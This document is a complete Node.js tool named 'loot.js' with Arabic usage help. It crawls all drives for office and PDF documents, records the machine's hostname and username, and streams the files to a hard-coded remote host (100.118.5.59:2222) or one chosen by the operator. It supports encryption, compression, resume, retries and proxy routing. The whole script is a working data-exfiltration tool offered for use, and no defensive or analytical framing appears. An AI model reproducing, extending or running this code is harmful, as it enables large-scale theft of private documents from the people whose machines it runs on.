#!/usr/bin/env node
/**
 * loot.js v2.0 — Unified Final
 * Features: gzip, AES-256-GCM, resume, SHA256, filters, config,
 *           HTML report, stats, proxy, aliases, log, rich progress
 */

const fs = require('fs');
const path = require('path');
const os = require('os');
const net = require('net');
const crypto = require('crypto');
const zlib = require('zlib');
const { Transform } = require('stream');

// ============ CONFIG ============
let SERVER_HOST = process.env.LOOT_HOST || '100.118.5.59';
let SERVER_PORT = parseInt(process.env.LOOT_PORT || '2222', 10);
const CHUNK_SIZE = 256 * 1024;
const SOCKET_BUFFER = 16 * 1024 * 1024;
const CACHE_FILE = path.join(process.cwd(), '.loot-cache.json');
const STATE_FILE = path.join(process.cwd(), '.loot-state.json');
const CONFIG_FILE = path.join(process.cwd(), 'loot.config.json');
const TARGET_EXTS = ['pdf','doc','docx','xls','xlsx','xlsm','xlm','docm','accd','accdb','txt','dotm','dotx','xltx','xlsb','ppt','pptx','potx','ppsx'];

const STATS = {
  startTime: Date.now(), filesScanned: 0, filesMatched: 0, bytesMatched: 0,
  filesUploaded: 0, filesFailed: 0, bytesUploaded: 0, retries: 0,
};

// ============ LOGGER ============
let LOG_STREAM = null;
function initLog(file) {
  if (!file) return;
  try { LOG_STREAM = fs.createWriteStream(file, { flags: 'a' }); LOG_STREAM.write(`\n===== ${new Date().toISOString()} =====\n`); }
  catch (e) { console.error(`[!] Cannot open log: ${e.message}`); }
}
function logMsg(m) { if (LOG_STREAM) LOG_STREAM.write(m + '\n'); }
function logBoth(m) { console.log(m); logMsg(m); }

// ============ CLI ============
const ALIASES = { s:'status', l:'loot', t:'test', h:'lhost', p:'lport', q:'quiet', e:'encryption', pw:'password', c:'compress' };
function parseArgs(argv) {
  const args = argv.slice(2), out = { _: [] };
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (a.startsWith('-')) {
      let key = a.replace(/^--?/, '');
      if (key.includes('=')) { const [k, ...r] = key.split('='); out[ALIASES[k] || k] = r.join('='); continue; }
      if (ALIASES[key]) key = ALIASES[key];
      const next = args[i + 1];
      if (next && !next.startsWith('-')) { out[key] = next; i++; } else out[key] = true;
    } else out._.push(a);
  }
  return out;
}

// ============ HELPERS ============
function humanSize(b) {
  if (b === 0) return '0 B';
  const u = ['B','KB','MB','GB','TB','PB'];
  const i = Math.floor(Math.log(b) / Math.log(1024));
  return `${(b / Math.pow(1024, i)).toFixed(i === 0 ? 0 : 2)}${u[i]}`;
}
function parseSize(s) {
  if (!s) return null;
  const m = String(s).match(/^([\d.]+)\s*(B|KB|MB|GB|TB)?$/i);
  if (!m) return null;
  const v = parseFloat(m[1]), u = (m[2] || 'B').toUpperCase();
  return Math.floor(v * ({ B:1, KB:1024, MB:1024**2, GB:1024**3, TB:1024**4 }[u]));
}
function parseAge(s) {
  if (!s) return null;
  const m = String(s).match(/^(\d+)([smhdw])$/i);
  if (!m) return null;
  return parseInt(m[1], 10) * ({ s:1, m:60, h:3600, d:86400, w:604800 }[m[2].toLowerCase()]) * 1000;
}
function deriveKey(pw, salt) { return crypto.scryptSync(pw, salt, 32, { N: 16384, r: 8, p: 1 }); }
function sha256File(p) {
  return new Promise((res, rej) => {
    const h = crypto.createHash('sha256'), rs = fs.createReadStream(p);
    rs.on('data', d => h.update(d));
    rs.on('end', () => res(h.digest('hex')));
    rs.on('error', rej);
  });
}

// ============ CACHE / STATE ============
function loadJSON(f, def) { try { if (fs.existsSync(f)) return JSON.parse(fs.readFileSync(f, 'utf8')); } catch (_) {} return def; }
function saveJSON(f, d) { try { fs.writeFileSync(f, JSON.stringify(d, null, 2)); } catch (_) {} }
function saveResult(k, d) { const c = loadJSON(CACHE_FILE, {}); c[k] = { timestamp: new Date().toISOString(), hostname: os.hostname(), username: os.userInfo().username, data: d }; saveJSON(CACHE_FILE, c); }
function loadResult(k) { return loadJSON(CACHE_FILE, {})[k] || null; }
function deleteResult(k) { const c = loadJSON(CACHE_FILE, {}); if (c[k]) { delete c[k]; saveJSON(CACHE_FILE, c); } }
function loadState() { return loadJSON(STATE_FILE, { uploaded: {} }); }
function saveState(s) { saveJSON(STATE_FILE, s); }
function loadConfig() { return loadJSON(CONFIG_FILE, {}); }
function applyConfig(args) {
  const cfg = loadConfig();
  for (const [k, v] of Object.entries(cfg)) if (args[k] === undefined) args[k] = v;
  return args;
}

// ============ DISK ============
function listRoots() {
  if (process.platform === 'win32') {
    const d = [];
    for (let c = 67; c <= 90; c++) { const x = String.fromCharCode(c) + ':\\'; try { if (fs.existsSync(x)) d.push(x); } catch (_) {} }
    return d;
  }
  if (fs.existsSync('/proc/mounts')) {
    try {
      const m = fs.readFileSync('/proc/mounts', 'utf8').split('\n').map(l => l.split(' ')[1]).filter(Boolean);
      const r = ['/'];
      for (const x of m) if (x && x !== '/' && fs.existsSync(x)) r.push(x);
      return [...new Set(r)];
    } catch (_) {}
  }
  return ['/'];
}
function* walk(root, skip) {
  const stack = [root];
  while (stack.length) {
    const cur = stack.pop();
    let entries;
    try { entries = fs.readdirSync(cur, { withFileTypes: true }); } catch (_) { continue; }
    for (const e of entries) {
      const full = path.join(cur, e.name);
      if (e.isSymbolicLink()) continue;
      if (e.isDirectory()) { if (!skip.has(e.name)) stack.push(full); }
      else if (e.isFile()) yield full;
    }
  }
}

// ============ SCAN PROGRESS ============
class ScanProgress {
  constructor() { this.start = Date.now(); this.i = 0; this.m = 0; this.ms = 0; this.dir = ''; this.t = null; this.last = 0; }
  run() { this.draw(true); this.t = setInterval(() => this.draw(true), 100); }
  tick(f, matched, sz) {
    this.i++;
    if (matched) { this.m++; if (sz) this.ms += sz; }
    if ((this.i & 0x3f) === 0) this.dir = path.dirname(f);
    this.draw();
  }
  draw(force = false) {
    const now = Date.now();
    if (!force && now - this.last < 100) return;
    this.last = now;
    const el = (now - this.start) / 1000, sp = el > 0 ? this.i / el : 0;
    const w = 30, pos = Math.floor((now / 80) % (w + 6));
    const bar = Array(w).fill('░');
    for (let i = 0; i < 6; i++) { const idx = pos - i; if (idx >= 0 && idx < w) bar[idx] = '█'; }
    const d = this.dir.length > 40 ? '…' + this.dir.slice(-39) : this.dir;
    process.stdout.write(`\r  [${bar.join('')}]  scanned: ${this.i.toLocaleString()}  matched: ${this.m.toLocaleString()}  ${humanSize(this.ms)}  ${sp.toFixed(0)} f/s  [${el.toFixed(1)}s]  ${d}`.slice(0, 200));
  }
  stop() { if (this.t) clearInterval(this.t); process.stdout.write('\r' + ' '.repeat(200) + '\r'); }
}

// ============ SCAN ============
function scan(opts = {}) {
  const { extFilter = null, showProgress = true, nameRegex = null, minSize = null, maxSize = null, newerThan = null, olderThan = null, includePaths = null, excludePaths = null } = opts;
  const roots = includePaths || listRoots();
  const skip = new Set(['node_modules','.git','proc','sys','dev','run','$Recycle.Bin','System Volume Information','Windows','Library','Caches']);
  const excl = new Set((excludePaths || []).map(p => p.toLowerCase()));
  const wanted = extFilter ? new Set(extFilter.map(e => e.toLowerCase())) : null;
  const regex = nameRegex ? new RegExp(nameRegex, 'i') : null;
  const stats = {}, files = [];
  const prog = showProgress ? new ScanProgress() : null;
  if (prog) prog.run();
  const now = Date.now();
  try {
    for (const r of roots) {
      for (const f of walk(r, skip)) {
        if (excl.size) { const fl = f.toLowerCase(); if ([...excl].some(ex => fl.startsWith(ex))) { if (prog) prog.tick(f, false); continue; } }
        const ext = path.extname(f).slice(1).toLowerCase();
        if (!ext || !TARGET_EXTS.includes(ext)) { if (prog) prog.tick(f, false); continue; }
        if (wanted && !wanted.has(ext)) { if (prog) prog.tick(f, false); continue; }
        if (regex && !regex.test(path.basename(f))) { if (prog) prog.tick(f, false); continue; }
        let st;
        try { st = fs.statSync(f); } catch (_) { if (prog) prog.tick(f, false); continue; }
        if (minSize !== null && st.size < minSize) { if (prog) prog.tick(f, false); continue; }
        if (maxSize !== null && st.size > maxSize) { if (prog) prog.tick(f, false); continue; }
        if (newerThan !== null && now - st.mtimeMs > newerThan) { if (prog) prog.tick(f, false); continue; }
        if (olderThan !== null && now - st.mtimeMs < olderThan) { if (prog) prog.tick(f, false); continue; }
        if (!stats[ext]) stats[ext] = { count: 0, size: 0 };
        stats[ext].count++; stats[ext].size += st.size;
        files.push({ path: f, ext, size: st.size, mtime: st.mtimeMs });
        if (prog) prog.tick(f, true, st.size);
      }
    }
  } finally { if (prog) prog.stop(); }
  STATS.filesScanned = prog ? prog.i : 0;
  STATS.filesMatched = files.length;
  STATS.bytesMatched = files.reduce((s, f) => s + f.size, 0);
  return { stats, files };
}

// ============ RICH PROGRESS ============
class RichProgress {
  constructor(totalFiles, totalBytes) {
    this.tf = totalFiles; this.tb = totalBytes; this.df = 0; this.db = 0;
    this.cf = ''; this.cs = 0; this.csent = 0; this.start = Date.now(); this.t = null;
  }
  run() { this.draw(true); this.t = setInterval(() => this.draw(true), 200); }
  cur(file, size) { this.cf = path.basename(file); this.cs = size; this.csent = 0; this.draw(true); }
  add(n) { this.csent += n; this.db += n; this.draw(); }
  done() { this.df++; this.draw(true); }
  bar(p, l) { const f = Math.floor((p / 100) * l); return '█'.repeat(f) + '░'.repeat(l - f); }
  fmt(s) { if (!isFinite(s)) return '--:--'; return `${Math.floor(s/60)}:${String(Math.floor(s%60)).padStart(2,'0')}`; }
  draw(force = false) {
    if (!force && Date.now() - (this.last || 0) < 100) return;
    this.last = Date.now();
    const el = (Date.now() - this.start) / 1000 || 0.001;
    const sp = this.db / el, rem = this.tb - this.db, eta = sp > 0 ? rem / sp : 0;
    const cp = this.cs ? (this.csent / this.cs) * 100 : 0;
    const tp = this.tb ? (this.db / this.tb) * 100 : 0;
    process.stdout.write(
      `\r  📁 [${this.bar(cp, 25)}] ${cp.toFixed(1).padStart(5)}% ${humanSize(this.csent)}/${humanSize(this.cs)}\n` +
      `  📊 [${this.bar(tp, 25)}] ${tp.toFixed(1).padStart(5)}% ${this.df}/${this.tf} files  ${humanSize(this.db)}/${humanSize(this.tb)}  ${humanSize(sp)}/s  ETA ${this.fmt(eta)}   ` +
      `\x1b[1A`
    );
  }
  stop() { if (this.t) clearInterval(this.t); process.stdout.write('\n'); }
}

// ============ CONNECT ============
function connectViaHttpProxy(proxyUrl, host, port) {
  return new Promise((res, rej) => {
    const u = new URL(proxyUrl);
    const s = net.connect(u.port || 8080, u.hostname, () => s.write(`CONNECT ${host}:${port} HTTP/1.1\r\nHost: ${host}:${port}\r\n\r\n`));
    let buf = '';
    const on = d => { buf += d.toString(); if (buf.includes('\r\n\r\n')) { s.off('data', on); if (buf.includes('200')) res(s); else rej(new Error(`Proxy refused: ${buf.split('\r\n')[0]}`)); } };
    s.on('data', on); s.once('error', rej);
  });
}
function connect(host, port, proxy) {
  if (proxy && proxy.startsWith('http://')) return connectViaHttpProxy(proxy, host, port);
  return new Promise((res, rej) => {
    const s = net.connect({ port, host }, () => {
      s.setNoDelay(true); s.setKeepAlive(true, 10000);
      try { s.setSendBufferSize(SOCKET_BUFFER); } catch (_) {}
      try { s.setRecvBufferSize(SOCKET_BUFFER); } catch (_) {}
      res(s);
    });
    s.once('error', rej);
  });
}
function writeLine(sock, str) { return new Promise((res, rej) => sock.write(str, e => e ? rej(e) : res())); }
function waitForAck(sock) {
  return new Promise((res, rej) => {
    const on = d => { sock.off('data', on); sock.off('error', rej); res(d.toString()); };
    sock.once('data', on); sock.once('error', rej);
  });
}

// ============ UPLOAD ONE FILE ============
async function uploadOne(sock, file, opts, progress) {
  const st = fs.statSync(file.path);
  const compress = opts.compress;
  const encrypt = opts.encryption;
  const hash = opts.hash || encrypt;
  const password = opts.password || '';

  const sha256 = hash ? await sha256File(file.path) : '';

  const flags = [];
  if (compress) flags.push('gz');
  if (encrypt) flags.push('enc');
  if (hash) flags.push(`sha=${sha256}`);
  let encSalt = null, encIv = null;
  if (encrypt) {
    encSalt = crypto.randomBytes(16);
    encIv = crypto.randomBytes(12);
    flags.push(`salt=${encSalt.toString('base64')}`);
    flags.push(`iv=${encIv.toString('base64')}`);
  }

  await writeLine(sock, `${st.size}\t${file.path}\t${flags.join(',')}\n`);
  const ack = await waitForAck(sock);
  if (!ack.startsWith('OK')) throw new Error(`Rejected: ${ack.trim()}`);
  progress.cur(file.path, st.size);

  let rs = fs.createReadStream(file.path, { highWaterMark: CHUNK_SIZE });
  let gz = compress ? zlib.createGzip({ level: 1 }) : null;
  let cipher = null;
  if (encrypt) {
    const key = deriveKey(password, encSalt);
    cipher = crypto.createCipheriv('aes-256-gcm', key, encIv);
  }

  let p = rs;
  if (gz) p = p.pipe(gz);
  if (cipher) p = p.pipe(cipher);

  await new Promise((res, rej) => {
    p.on('data', c => { const ok = sock.write(c); progress.add(c.length); if (!ok) { p.pause(); sock.once('drain', () => p.resume()); } });
    p.on('end', res); p.on('error', rej);
    rs.on('error', rej);
    if (gz) gz.on('error', rej);
    if (cipher) cipher.on('error', rej);
  });

  if (encrypt) await writeLine(sock, `AUTHTAG ${cipher.getAuthTag().toString('base64')}\n`);
  const done = await waitForAck(sock);
  if (!done.startsWith('OK')) throw new Error(`No confirm: ${done.trim()}`);
  if (hash) {
    const v = await waitForAck(sock);
    if (!v.startsWith('OK HASH')) throw new Error(`Hash verify failed: ${v.trim()}`);
  }
  progress.done();
}

// ============ UPLOAD FILES ============
async function uploadFiles(files, opts) {
  if (!files.length) { logBoth('[!] لا ملفات للرفع'); return; }

  const state = loadState();
  const filtered = opts.resume ? files.filter(f => !state.uploaded[f.path + ':' + f.size]) : files;
  if (opts.resume && filtered.length < files.length) logBoth(`[*] Resume: تخطي ${files.length - filtered.length} ملف`);
  if (!filtered.length) { logBoth('[!] كل الملفات مرفوعة'); return; }

  logBoth(`\n[*] Connecting to ${SERVER_HOST}:${SERVER_PORT}${opts.proxy ? ' via ' + opts.proxy : ''} ...`);
  let sock;
  try { sock = await connect(SERVER_HOST, SERVER_PORT, opts.proxy); }
  catch (e) { console.error(`[!] Connect failed: ${e.message}`); process.exit(1); }

  const helloExtra = opts.password ? ` AUTH=${crypto.createHash('sha256').update(opts.password).digest('hex').slice(0, 16)}` : '';
  await writeLine(sock, `HELLO LOOT_CLIENT v2.0${helloExtra}\n`);
  const hello = await waitForAck(sock);
  if (!hello.startsWith('OK')) { console.error('[!] Handshake failed:', hello); process.exit(1); }
  logBoth('[+] Connected.');

  const totalBytes = filtered.reduce((s, f) => s + f.size, 0);
  const progress = opts.quiet ? { cur(){}, add(){}, done(){} } : new RichProgress(filtered.length, totalBytes);
  if (!opts.quiet) progress.run();

  const maxRetries = parseInt(opts.retry || '3', 10);

  for (let i = 0; i < filtered.length; i++) {
    const f = filtered[i];
    let attempt = 0, success = false;
    while (attempt <= maxRetries && !success) {
      try {
        await uploadOne(sock, f, opts, progress);
        STATS.filesUploaded++; STATS.bytesUploaded += f.size;
        state.uploaded[f.path + ':' + f.size] = { size: f.size, time: Date.now() };
        saveState(state);
        success = true;
      } catch (e) {
        attempt++; STATS.retries++;
        logMsg(`[!] Failed (${attempt}/${maxRetries + 1}): ${f.path} — ${e.message}`);
        if (attempt <= maxRetries) {
          const delay = Math.min(1000 * Math.pow(2, attempt), 10000);
          if (!opts.quiet) console.error(`  [~] Retry in ${delay}ms...`);
          await new Promise(r => setTimeout(r, delay));
          try { sock.destroy(); } catch (_) {}
          try {
            sock = await connect(SERVER_HOST, SERVER_PORT, opts.proxy);
            await writeLine(sock, `HELLO LOOT_CLIENT v2.0${helloExtra}\n`);
            await waitForAck(sock);
          } catch (_) {}
        } else { STATS.filesFailed++; break; }
      }
    }
  }

  if (!opts.quiet) progress.stop();

  const el = (Date.now() - STATS.startTime) / 1000;
  logBoth('\n=========================================');
  logBoth(`  Uploaded : ${STATS.filesUploaded} / ${filtered.length}`);
  logBoth(`  Failed   : ${STATS.filesFailed}`);
  logBoth(`  Retries  : ${STATS.retries}`);
  logBoth(`  Bytes    : ${humanSize(STATS.bytesUploaded)}`);
  logBoth(`  Time     : ${el.toFixed(1)}s`);
  logBoth(`  Avg      : ${humanSize(STATS.bytesUploaded / el)}/s`);
  logBoth('=========================================');

  if (opts.stats) {
    logBoth(`\n[📊 Live Stats]`);
    logBoth(`  Scanned  : ${STATS.filesScanned.toLocaleString()}`);
    logBoth(`  Matched  : ${STATS.filesMatched.toLocaleString()} (${humanSize(STATS.bytesMatched)})`);
    logBoth(`  Uploaded : ${STATS.filesUploaded.toLocaleString()} (${humanSize(STATS.bytesUploaded)})`);
    logBoth(`  Success  : ${((STATS.filesUploaded / Math.max(1, STATS.filesUploaded + STATS.filesFailed)) * 100).toFixed(1)}%`);
  }
  sock.end();
}

// ============ STATUS ============
function printTable(stats, ts, tc) {
  const exts = Object.keys(stats).sort((a, b) => stats[b].size - stats[a].size);
  if (!exts.length) { console.log('No matching files.'); return; }
  const mx = Math.max(...exts.map(e => e.length), 4);
  console.log('Per-type totals:');
  for (const e of exts) console.log(`  ${e.padEnd(mx, ' ')} --- ${humanSize(stats[e].size)}  (${stats[e].count} files)`);
  console.log('\n---------------------------------');
  console.log(`  TOTAL --- ${humanSize(ts)}  (${tc} files)`);
  console.log('---------------------------------');
}
function doStatus(quiet, useOld, opts = {}) {
  if (useOld) {
    const s = loadResult('status');
    if (!s) { console.log('[!] لا توجد نتيجة محفوظة'); return; }
    console.log(`[*] آخر مسح: ${s.timestamp}\n[*] الجهاز: ${s.hostname} (${s.username})\n`);
    printTable(s.data.stats, s.data.totalSize, s.data.totalCount);
    return;
  }
  console.log('[*] Scanning...\n');
  deleteResult('status');
  const { stats, files } = scan({ ...opts, showProgress: !quiet });
  const exts = Object.keys(stats);
  if (!exts.length) { console.log('No matching files.'); return; }
  let ts = 0, tc = 0;
  for (const e of exts) { ts += stats[e].size; tc += stats[e].count; }
  saveResult('status', { stats, totalSize: ts, totalCount: tc, filesCount: files.length });
  printTable(stats, ts, tc);
  console.log(`\n[✓] محفوظ في: ${CACHE_FILE}`);
}

// ============ DIFF ============
function doDiff(quiet) {
  const old = loadResult('status');
  if (!old) { console.log('[!] شغّل -status أولاً'); return; }
  console.log('[*] Scanning...\n');
  const { stats, files } = scan({ showProgress: !quiet });
  const oldE = new Set(Object.keys(old.data.stats)), newE = new Set(Object.keys(stats));
  const added = [], removed = [], changed = [];
  for (const e of newE) {
    if (!oldE.has(e)) added.push(e);
    else if (old.data.stats[e].size !== stats[e].size) changed.push({ ext: e, old: old.data.stats[e], new: stats[e] });
  }
  for (const e of oldE) if (!newE.has(e)) removed.push(e);
  console.log('\n=== DIFF ===');
  if (added.length) console.log('➕ جديدة:', added.join(', '));
  if (removed.length) console.log('➖ محذوفة:', removed.join(', '));
  if (changed.length) {
    console.log('🔄 تغييرات:');
    for (const c of changed) {
      const ds = c.new.size - c.old.size, dc = c.new.count - c.old.count;
      console.log(`  ${c.ext.padEnd(8)} ${ds > 0 ? '+' : ''}${humanSize(Math.abs(ds))} (${dc > 0 ? '+' : ''}${dc} files)`);
    }
  }
  if (!added.length && !removed.length && !changed.length) console.log('لا تغييرات');
  let ts = 0, tc = 0;
  for (const e of newE) { ts += stats[e].size; tc += stats[e].count; }
  saveResult('status', { stats, totalSize: ts, totalCount: tc, filesCount: files.length });
  console.log('\n[✓] تم تحديث النتيجة');
}

// ============ EXPORT ============
function doExport(format) {
  const s = loadResult('status');
  if (!s) { console.log('[!] شغّل -status أولاً'); return; }
  const ts = new Date().toISOString().replace(/[:.]/g, '-');
  if (format === 'csv') {
    const f = `loot-export-${ts}.csv`, l = ['ext,count,size_bytes,size_human'];
    for (const [e, v] of Object.entries(s.data.stats)) l.push(`${e},${v.count},${v.size},${humanSize(v.size)}`);
    l.push(`TOTAL,${s.data.totalCount},${s.data.totalSize},${humanSize(s.data.totalSize)}`);
    fs.writeFileSync(f, l.join('\n'));
    console.log(`[✓] ${f}`);
  } else {
    const f = `loot-export-${ts}.json`;
    fs.writeFileSync(f, JSON.stringify(s, null, 2));
    console.log(`[✓] ${f}`);
  }
}

// ============ HTML REPORT ============
function doReport(format) {
  const s = loadResult('status');
  if (!s) { console.log('[!] شغّل -status أولاً'); return; }
  if (format !== 'html') { console.log('[!] مدعوم: html'); return; }
  const ts = new Date().toISOString().replace(/[:.]/g, '-'), f = `loot-report-${ts}.html`;
  const exts = Object.entries(s.data.stats).sort((a, b) => b[1].size - a[1].size);
  const mx = Math.max(...exts.map(([, v]) => v.size), 1);
  const rows = exts.map(([e, v]) => {
    const pct = (v.size / s.data.totalSize) * 100, bw = (v.size / mx) * 100;
    return `<tr><td class="ext">${e}</td><td class="num">${v.count.toLocaleString()}</td><td class="num">${humanSize(v.size)}</td><td class="num">${pct.toFixed(1)}%</td><td class="bar-cell"><div class="bar" style="width:${bw}%"></div></td></tr>`;
  }).join('\n');
  const html = `<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><title>Loot Report</title><style>
*{box-sizing:border-box;margin:0;padding:0}body{font-family:-apple-system,Segoe UI,Roboto,sans-serif;background:#0d1117;color:#c9d1d9;padding:40px}
.container{max-width:1100px;margin:0 auto}h1{color:#58a6ff;margin-bottom:8px;font-size:28px}.meta{color:#8b949e;margin-bottom:30px;font-size:14px}
.cards{display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:16px;margin-bottom:30px}
.card{background:#161b22;border:1px solid #30363d;border-radius:8px;padding:20px}
.card .label{color:#8b949e;font-size:12px;text-transform:uppercase;letter-spacing:1px}
.card .value{color:#58a6ff;font-size:28px;font-weight:700;margin-top:6px}
table{width:100%;border-collapse:collapse;background:#161b22;border:1px solid #30363d;border-radius:8px;overflow:hidden}
th{background:#21262d;color:#8b949e;text-align:left;padding:12px 16px;font-size:12px;text-transform:uppercase;letter-spacing:1px}
td{padding:12px 16px;border-top:1px solid #30363d}tr:hover td{background:#1c2128}
.ext{color:#f0883e;font-weight:600;font-family:monospace}.num{text-align:right;font-family:monospace}
.bar-cell{width:200px;padding:8px 16px}.bar{height:20px;background:linear-gradient(90deg,#58a6ff,#1f6feb);border-radius:4px;min-width:2px}
.total-row td{background:#21262d;font-weight:700;color:#58a6ff;border-top:2px solid #58a6ff}
footer{margin-top:30px;color:#8b949e;font-size:12px;text-align:center}
</style></head><body><div class="container">
<h1>📊 Loot Report</h1>
<div class="meta">${s.timestamp} | ${s.hostname} | ${s.username}</div>
<div class="cards">
<div class="card"><div class="label">Total Files</div><div class="value">${s.data.totalCount.toLocaleString()}</div></div>
<div class="card"><div class="label">Total Size</div><div class="value">${humanSize(s.data.totalSize)}</div></div>
<div class="card"><div class="label">Types</div><div class="value">${exts.length}</div></div>
<div class="card"><div class="label">Scanned</div><div class="value">${(s.data.filesCount || 0).toLocaleString()}</div></div>
</div>
<table><thead><tr><th>Extension</th><th>Count</th><th>Size</th><th>%</th><th>Distribution</th></tr></thead>
<tbody>${rows}
<tr class="total-row"><td>TOTAL</td><td class="num">${s.data.totalCount.toLocaleString()}</td><td class="num">${humanSize(s.data.totalSize)}</td><td class="num">100%</td><td></td></tr>
</tbody></table>
<footer>loot.js v2.0 — ${new Date().toISOString()}</footer>
</div></body></html>`;
  fs.writeFileSync(f, html);
  console.log(`[✓] تقرير HTML: ${f}`);
}

// ============ LOOT ============
function parseLootOpt(opt) {
  if (!opt || opt === true || opt === 'all') return null;
  return String(opt).split(/[+,]/).map(s => s.trim().toLowerCase()).filter(Boolean);
}
async function doLoot(option, quiet, scanOpts, uploadOpts) {
  const filter = parseLootOpt(option);
  logBoth('[*] Scanning for: ' + (filter ? filter.join(', ') : 'ALL types'));
  const { stats, files } = scan({ ...scanOpts, extFilter: filter, showProgress: !quiet });
  if (!files.length) { logBoth('[!] No files.'); return; }
  const exts = Object.keys(stats).sort((a, b) => stats[b].size - stats[a].size);
  logBoth('\n[+] Found:');
  const mx = Math.max(...exts.map(e => e.length));
  let ts = 0;
  for (const e of exts) { const v = stats[e]; logBoth(`  ${e.padEnd(mx, ' ')} --- ${humanSize(v.size)}  (${v.count} files)`); ts += v.size; }
  logBoth(`\n[+] Total: ${humanSize(ts)} across ${files.length} files`);
  saveResult('loot-scan', { stats, files: files.map(f => ({ path: f.path, size: f.size })) });
  if (uploadOpts['dry-run']) { logBoth('\n[!] DRY RUN'); return; }
  files.sort((a, b) => b.size - a.size);
  await uploadFiles(files, uploadOpts);
}

// ============ TEST ============
async function doTest(sizeArg, keep, opts) {
  const size = sizeArg ? parseSize(sizeArg) || 1024 ** 3 : 1024 ** 3;
  const tmp = path.join(os.tmpdir(), `loot-test-${Date.now()}.bin`);
  console.log(`[*] Creating ${humanSize(size)} test file...`);
  await createDummy(tmp, size);
  const files = [{ path: tmp, ext: 'bin', size }];
  await uploadFiles(files, { ...opts, resume: false, retry: 0 });
  try { fs.unlinkSync(tmp); } catch (_) {}
  if (!keep) {
    try {
      const s = await connect(SERVER_HOST, SERVER_PORT, opts.proxy);
      await writeLine(s, 'HELLO LOOT_CLIENT v2.0\n');
      await waitForAck(s);
      await writeLine(s, 'DELETE_TEST\n');
      const r = await waitForAck(s);
      console.log(`[*] حذف من السيرفر: ${r.trim()}`);
      s.end();
    } catch (e) { console.error(`[!] Delete failed: ${e.message}`); }
  }
}
function createDummy(file, size) {
  return new Promise((res, rej) => {
    const ws = fs.createWriteStream(file), chunk = Buffer.alloc(1024 * 1024, 0xAB);
    let w = 0;
    (function next() {
      if (w >= size) { ws.end(res); return; }
      const n = Math.min(chunk.length, size - w);
      ws.write(n === chunk.length ? chunk : chunk.slice(0, n), e => { if (e) return rej(e); w += n; next(); });
    })();
    ws.on('error', rej);
  });
}

// ============ MAIN ============
(async function main() {
  let args = applyConfig(parseArgs(process.argv));
  const quiet = !!args.quiet || !!args.q;

  if (args.lhost && args.lhost !== true) SERVER_HOST = String(args.lhost).trim();
  if (args.lport && args.lport !== true) {
    const p = parseInt(args.lport, 10);
    if (isNaN(p) || p < 1 || p > 65535) { console.error(`[!] -lport غير صالح`); process.exit(1); }
    SERVER_PORT = p;
  }
  if (args.log && args.log !== true) initLog(String(args.log));

  const scanOpts = {
    minSize: parseSize(args['min-size']), maxSize: parseSize(args['max-size']),
    newerThan: parseAge(args['newer-than']), olderThan: parseAge(args['older-than']),
    nameRegex: args.filter,
    includePaths: args.include ? String(args.include).split(',').map(s => s.trim()) : null,
    excludePaths: args.exclude ? String(args.exclude).split(',').map(s => s.trim()) : null,
  };
  const uploadOpts = {
    compress: !!args.compress, hash: !!args.hash,
    encryption: !!args.encryption, password: args.password || '',
    resume: !!args.resume, retry: args.retry || '3',
    proxy: args.proxy || null, 'dry-run': !!args['dry-run'],
    stats: !!args.stats, quiet,
  };

  if (args.status) doStatus(quiet, false, scanOpts);
  else if (args['status.old']) doStatus(quiet, true);
  else if (args.diff) doDiff(quiet);
  else if (args.export) doExport(String(args.export).toLowerCase());
  else if (args.report) doReport(String(args.report).toLowerCase());
  else if (args.test !== undefined) await doTest(args.test === true ? null : args.test, !!args.keep, uploadOpts);
  else if (args.loot !== undefined) await doLoot(args.loot, quiet, scanOpts, uploadOpts);
  else {
    console.log(`
╔══════════════════════════════════════════════════════════╗
║                  loot.js v2.0 — Usage                     ║
╚══════════════════════════════════════════════════════════╝

🌐 السيرفر:
  -lhost/-h <ip>     -lport/-p <port>

📋 الأوامر:
  -status/-s              مسح + حفظ
  -status.old             عرض آخر نتيجة
  -diff                   مقارنة
  -export json|csv        تصدير
  -report html            تقرير HTML+CSS
  -loot/-l <opt>          مسح + رفع
  -test/-t [size]         اختبار سرعة

🔐 التشفير/الضغط:
  -encryption/-e          AES-256-GCM
  -password/-pw="..."     كلمة مرور التشفير
  -compress/-c            ضغط Gzip
  -hash                   SHA256 verify
  -resume                 استئناف
  -retry 3                إعادة المحاولة

🔍 الفلترة:
  -filter "regex"  -min-size 1MB  -max-size 100MB
  -newer-than 7d   -older-than 30d
  -include "C:\\Users"  -exclude "C:\\Windows"

🌐 الشبكة:
  -proxy http://proxy:8080

⚙️  أخرى:
  -config loot.config.json  -log loot.log
  -stats  -quiet/-q  --keep

أمثلة:
  node loot.js -loot -e -pw="secret" -c
  node loot.js -loot docx -h 192.168.1.50 -p 2222 -resume
  node loot.js -report html
  node loot.js -status -min-size 1MB -newer-than 7d
`);
    process.exit(1);
  }
})();
